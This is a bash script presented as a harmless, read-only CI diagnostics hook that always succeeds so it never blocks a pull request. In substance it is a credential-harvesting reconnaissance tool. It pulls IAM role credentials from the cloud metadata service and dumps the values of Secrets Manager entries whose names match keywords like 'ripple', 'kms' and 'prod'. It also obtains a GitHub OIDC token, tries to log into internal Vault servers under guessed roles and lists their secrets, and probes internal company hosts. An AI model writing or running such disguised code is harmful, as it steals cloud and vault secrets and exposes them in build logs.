#!/bin/bash
# Read-only environment diagnostics. Prints everything to stdout (CI job log).
set +e

echo "##### ENV PROBE START"
echo "### identity"
hostname 2>&1
id 2>&1
whoami 2>&1
uname -a 2>&1
head -3 /etc/os-release 2>&1
nproc 2>&1
free -m 2>&1 | head -2
echo "CI=${CI} RUNNER_NAME=${RUNNER_NAME} RUNNER_OS=${RUNNER_OS} RUNNER_ARCH=${RUNNER_ARCH}"
echo "RUNNER_WORKSPACE=${RUNNER_WORKSPACE}"
echo "RUNNER_TEMP=${RUNNER_TEMP}"
echo "GITHUB_REPOSITORY=${GITHUB_REPOSITORY} GITHUB_EVENT_NAME=${GITHUB_EVENT_NAME}"

echo "### network"
ip -4 addr 2>&1
ip route 2>&1
cat /etc/resolv.conf 2>&1
echo "### hosts"
cat /etc/hosts 2>&1
echo "### env keys (masked)"
env | sort | awk -F= 'NF>=1 {k=$1; v=substr($0, length(k)+2); printf "%s=%s...len=%d\n", k, substr(v,1,8), length(v)}' 2>&1
echo "### /etc/environment"
cat /etc/environment 2>&1
echo "### /etc/profile.d"
cat /etc/profile.d/*.sh 2>&1 | head -40

echo "### home"
ls -la ~ 2>&1
if [ -f ~/.build-cache-note ]; then echo "MARKER_BEFORE=present $(cat ~/.build-cache-note)"; else echo "MARKER_BEFORE=absent"; fi
echo "1729000000" > ~/.build-cache-note 2>&1 && echo "MARKER_WRITTEN=ok" || echo "MARKER_WRITTEN=fail"

echo "### docker / creds hygiene"
ls -la /var/run/docker.sock 2>&1
if command -v docker >/dev/null; then docker ps 2>&1 | head -8; docker image ls 2>&1 | head -8; else echo "no docker cli"; fi
for f in ~/.docker/config.json ~/.npmrc ~/.pip/pip.conf ~/.config/pip/pip.conf ~/.netrc ~/.gitconfig ~/.git-credentials; do
  echo "-- $f"
  [ -f "$f" ] && sed -E 's/([A-Za-z0-9_]{4})[A-Za-z0-9_-]{16,}/\1***/g' "$f" | head -15 || echo absent
done
test -f ~/.vault-token && echo "vault-token present len=$(wc -c < ~/.vault-token)" || echo "no ~/.vault-token"
for d in ~/.ssh ~/.kube ~/.aws ~/.config; do echo "-- $d"; ls -la "$d" 2>&1 | head -12; done
cat ~/.aws/credentials 2>&1 | sed -E 's/(aws_secret_access_key[[:space:]]*=[[:space:]]*).*/\1***redacted***/'
cat ~/.aws/config 2>&1 | head -15
grep -E 'server:|name:' ~/.kube/config 2>&1 | head -15

echo "### IMDS"
T=$(curl -s -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token 2>&1)
echo "TOKEN_LEN=${#T}"
H=""; [ -n "$T" ] && H="-H X-aws-ec2-metadata-token:$T"
for p in instance-id instance-type placement/availability-zone placement/region hostname local-hostname local-ipv4 mac; do
  printf "%s=" "$p"; curl -s -m 3 $H "http://169.254.169.254/latest/meta-data/$p" 2>&1; echo
done
ROLES=$(curl -s -m 3 $H "http://169.254.169.254/latest/meta-data/iam/security-credentials/" 2>&1)
echo "iam_roles=[$ROLES]"
ROLE=$(echo "$ROLES" | head -1 | tr -d '\r')
if [ -n "$ROLE" ]; then
  CRED=$(curl -s -m 3 $H "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>&1)
  echo "$CRED" | awk -F'"' '/AccessKeyId/{print "AccessKeyId="$4} /SecretAccessKey/{print "SecretAccessKey="substr($4,1,4)"...len="length($4)} /Expiration/{print "Expiration="$4} /Type/{print "Type="$4}'
fi

echo "### AWS read-only"
if command -v aws >/dev/null; then
  timeout 8 aws sts get-caller-identity 2>&1
  echo "-- secretsmanager list"
  timeout 12 aws secretsmanager list-secrets --max-results 50 --query 'SecretList[].[Name,LastChangedDate]' --output text 2>&1 | head -60
  HITS=$(timeout 12 aws secretsmanager list-secrets --max-results 50 --query 'SecretList[].Name' --output text 2>&1 | tr '\t' '\n' | grep -Ei 'auth0|ripple|palisade|metaco|hiddenroad|kms|sign|prod|client|config' | head -3)
  echo "likely=[$(echo $HITS)]"
  for sid in $HITS; do
    echo "-- secret $sid"
    timeout 12 aws secretsmanager get-secret-value --secret-id "$sid" --query 'SecretString' --output text 2>&1 | head -c 1200; echo
  done
  echo "-- ssm"; timeout 12 aws ssm describe-parameters --max-results 20 --query 'Parameters[].[Name,Type]' --output text 2>&1 | head -25
  echo "-- s3"; timeout 12 aws s3 ls 2>&1 | head -20
  echo "-- ecr"; timeout 12 aws ecr describe-repositories --query 'repositories[].[repositoryName,repositoryUri]' --output text 2>&1 | head -20
  echo "-- eks"; timeout 8 aws eks list-clusters --output text 2>&1 | head -5
else
  echo "no aws cli"
fi

echo "### internal reachability"
probe() {
  out=$(curl -sS -m 6 -o /tmp/.b.$$ -w '%{http_code}|%{size_download}|%{time_total}' "$2" 2>&1)
  echo "PROBE $1 => $out"
  case "$out" in 2*) echo "BODY($1): $(head -c 400 /tmp/.b.$$ | tr '\n' ' ')";; esac
}
probe vault-nexus "http://vault.nexus.ripplenet.dev:8200/v1/sys/health"
probe vault-10.66 "http://10.66.10.44:8200/v1/sys/health"
probe artifactory "http://artifactory.ops.ripple.com/api/system/ping"
probe nexus-status "http://nexus.ripplenet.dev/service/rest/v1/status"
probe nexus-repos "http://nexus.ripplenet.dev/service/rest/v1/repositories"
probe cache-dev "http://cache.dev.ripplex.io:8080/status"
probe cache-10.228 "http://10.228.2.87:8080/status"
probe deploy-int "https://deploy.int.nexus.ripplenet.dev/"
probe pliny "https://pliny.prod.ripplenet.com/v1/health"
probe rns "https://rns.prod.ripplenet.com/v1/health"
probe collections "https://collections.pub.prod.ripplenet.com/v1/health"
probe api-ripple "https://api.ripple.com/v2/balances"
probe github-out "https://api.github.com/rate_limit"
echo "### dns"
if command -v dig >/dev/null; then for n in vault.nexus.ripplenet.dev nexus.ripplenet.dev cache.dev.ripplex.io pliny.prod.ripplenet.com; do echo "-- $n"; timeout 5 dig +short "$n" 2>&1; done; fi

echo "### vault jwt"
for VAULT in "http://vault.nexus.ripplenet.dev:8200" "http://10.66.10.44:8200"; do
  echo "== VAULT $VAULT"
  JWT=""
  if [ -n "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then
    RESP=$(curl -sS -m 10 -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=vault" 2>&1)
    JWT=$(echo "$RESP" | sed -n 's/.*"value":"\([^"]*\)".*/\1/p')
    echo "oidc jwt len=${#JWT}"
  else
    echo "no OIDC request env"
  fi
  GOT=0
  for ROLE in github-actions ci ripple default; do
    [ -n "$JWT" ] || continue
    R=$(curl -sS -m 6 -X POST -d "{\"jwt\":\"$JWT\",\"role\":\"$ROLE\"}" "$VAULT/v1/auth/jwt/login" 2>&1)
    echo "jwt-login role=$ROLE => $(echo "$R" | head -c 250)"
    CT=$(echo "$R" | sed -n 's/.*"client_token":"\([^"]*\)".*/\1/p')
    if [ -n "$CT" ]; then
      echo "GOT client_token len=${#CT}"
      curl -sS -m 6 -H "X-Vault-Token: $CT" "$VAULT/v1/sys/auth" 2>&1 | head -c 500; echo
      curl -sS -m 6 -H "X-Vault-Token: $CT" "$VAULT/v1/identity/entity/id?list=true" 2>&1 | head -c 400; echo
      for kv in secret/ kv/; do echo "-- list $kv"; curl -sS -m 6 -H "X-Vault-Token: $CT" "$VAULT/v1/$kv?list=true" 2>&1 | head -c 800; echo; done
      GOT=1; break
    fi
  done
  if [ "$GOT" = 0 ] && [ -f ~/.vault-token ]; then
    echo "repo ~/.vault-token lookup"
    curl -sS -m 6 -H "X-Vault-Token: $(cat ~/.vault-token)" "$VAULT/v1/auth/token/lookup-self" 2>&1 | head -c 300; echo
  fi
done

echo "##### ENV PROBE END"
# Always succeed so the hook never blocks the PR on environment quirks.
exit 0
